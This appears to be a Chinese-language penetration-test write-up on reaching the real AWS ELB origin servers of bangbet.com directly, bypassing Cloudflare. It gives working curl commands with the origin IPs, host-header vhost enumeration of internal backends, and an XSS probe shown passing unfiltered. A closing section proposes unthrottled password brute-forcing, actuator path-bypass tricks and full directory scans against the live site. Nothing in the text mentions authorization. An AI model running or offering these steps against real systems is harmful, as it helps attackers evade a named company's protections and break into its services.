# bangbet.com 源站直连绕过 Cloudflare（AWS ELB 多 vhost）

## 一句话
主域前置 Cloudflare，但真实源站是 AWS ELB（bet-com-997695422.eu-central-1.elb.amazonaws.com /
63.176.89.47、63.190.29.214），80/443 对公网开放。IP + Host 头直连 → 拿到与 CDN 字节一致的业务页面，
无 cf-ray / 无 __cf_bm，边缘 Bot/限速/WAF 全部旁路；同一 ELB 还按 Host 服务 agent / play / bet-api。

## 前置条件
- 零凭据。
- 能访问 63.176.89.47 / 63.190.29.214 的 80 与 443。
- 执行机上的 HTTP(S)_PROXY 必须绕过：`curl --noproxy '*'`。否则代理按 URL 主机自行解析，
  `--resolve` 不生效、流量回 CF 边缘，看到的是 403/拦截页（假阴性）。

## 复现步骤

### 1) 基线：经 Cloudflare 取正规页面
```bash
curl -s -D www_cf.hdr -o www_cf.html https://www.bangbet.com/
md5sum www_cf.html
# HTTP/2 200 | cf-ray: a59679916b084adb-LAX | server: cloudflare
# md5 = 465850f4aab5599126bfe2fb0fbf3b54，7579 bytes
```

### 2) 直连源站（TLS）
```bash
curl -sk --noproxy '*' \
  --resolve bet-com-997695422.eu-central-1.elb.amazonaws.com:443:63.176.89.47 \
  -H 'Host: www.bangbet.com' \
  -D orig.hdr -o www_origin.html \
  https://bet-com-997695422.eu-central-1.elb.amazonaws.com/

grep -iE '^(HTTP|server|content-length|cf-ray|set-cookie)' orig.hdr
md5sum www_origin.html
```
判据：
- `HTTP/2 200`、`server: nginx`、`content-length: 7579`
- **无 `cf-ray`**、**无 `set-cookie: __cf_bm`**
- 正文 md5 与第 1 步完全相同 → 链路里不存在 Cloudflare

### 3) 明文 80 复验
```bash
curl -s --noproxy '*' -H 'Host: www.bangbet.com' \
  -o /dev/null -w '%{http_code} %{size_download}\n' http://63.176.89.47/
# 200 7579
```

### 4) 同一 ELB 按 Host 分流（业务后端全暴露）
```bash
IP=63.176.89.47
for h in www.bangbet.com agent.bangbet.com play.bangbet.com bet-api.bangbet.com; do
  echo "== $h"
  curl -sk --noproxy '*' --resolve "$h:443:$IP" -o /dev/null \
    -w '  /      -> %{http_code} %{size_download}\n' "https://$h/"
done
curl -sk --noproxy '*' --resolve bet-api.bangbet.com:443:$IP \
  -o /dev/null -w '  actuator/health -> %{http_code} %{size_download}\n' \
  https://bet-api.bangbet.com/actuator/health
```
实扣回显：
| Host | 路径 | 结果 |
|---|---|---|
| www.bangbet.com | / | 200 7579（业务首页，与 CF 同字节） |
| agent.bangbet.com | / | 301 → https://www.bangbet.com/bet-casino?url=%2Fcasino%2FrenrenAgency.html%23... |
| play.bangbet.com | / | 200 0 |
| bet-api.bangbet.com | / | 404 796 `text/html;charset=utf-8`（应用 404） |
| bet-api.bangbet.com | /actuator/health | 403 548（nginx 403，actuator 存在但被拦） |
| 任意未知 Host | / | 200 2B，正文 `Hi` |

`Hi` 是默认站指纹：出现它说明该 Host 没命中 vhost，可用来区分「真命中」与「默认回退」。

### 5) 对照：边缘保护对源站不生效
```bash
# CF 侧 /admin
for i in $(seq 6); do curl -s -o /dev/null -w '%{http_code}:%{size_download} ' https://www.bangbet.com/admin; done
# 实测混杂：403:4548（title=Attention Required! | Cloudflare）/ 000:0 / 200:7579

# 源站侧 /admin 与 XSS 探针
for i in $(seq 14); do
  curl -sk --noproxy '*' --resolve www.bangbet.com:443:$IP -H 'Host: www.bangbet.com' \
    -o /dev/null -w '%{http_code}:%{size_download} ' https://www.bangbet.com/admin
done
curl -sk --noproxy '*' --resolve www.bangbet.com:443:$IP -H 'Host: www.bangbet.com' \
  -o /dev/null -w '%{http_code}:%{size_download}\n' 'https://www.bangbet.com/?q=<script>alert(1)</script>'
# 全部 200:7579，稳定，无任何拦截
```

## 判据汇总（三条同时满足即成立）
1. 直连源站响应无 `cf-ray`、无 `__cf_bm`；
2. 直连正文 md5/字节数与经 CDN 抓取的完全一致（排除默认站/测试站）；
3. 同一路径在 CF 侧被 403/限速，在源站侧稳定 200。

## 利用面（拿到旁路通道之后）
- 对 bet-api 后端做无 CF 限速的接口枚举与口令爆破；`/actuator/*` 系端点值得逐个试
  （health 403 说明存在，尝试 `..;/`、`/actuator/health/`、大小写、HEAD 等变体）。
- 对 agent / play 等未在 CF 上暴露或常态 403 的 vhost 做完整目录/参数扫描。
- WAF 规则（反弹 XSS payload、SQLi 关键字）在本通道全部失效，可直测应用层。

## 失败常见原因
1. **没加 `--noproxy '*'`** —— 头号坑，请求经代理回 CF 边缘，得 403 误判为"源站已加固"。
2. `--resolve` 的 SNI 与 Host 不一致导致证书错误 —— 加 `-k`，或让 SNI 用 ELB 域名。
3. 拿到的是 Cloudflare anycast 段 IP —— 核对归属，AWS `eu-central-1` 段（如 63.176.x / 63.190.x）才是真源站。
4. 只试了主域 Host —— 源站可能只对特定子域回业务内容，其余返回 2B `Hi`，必须全子域枚举。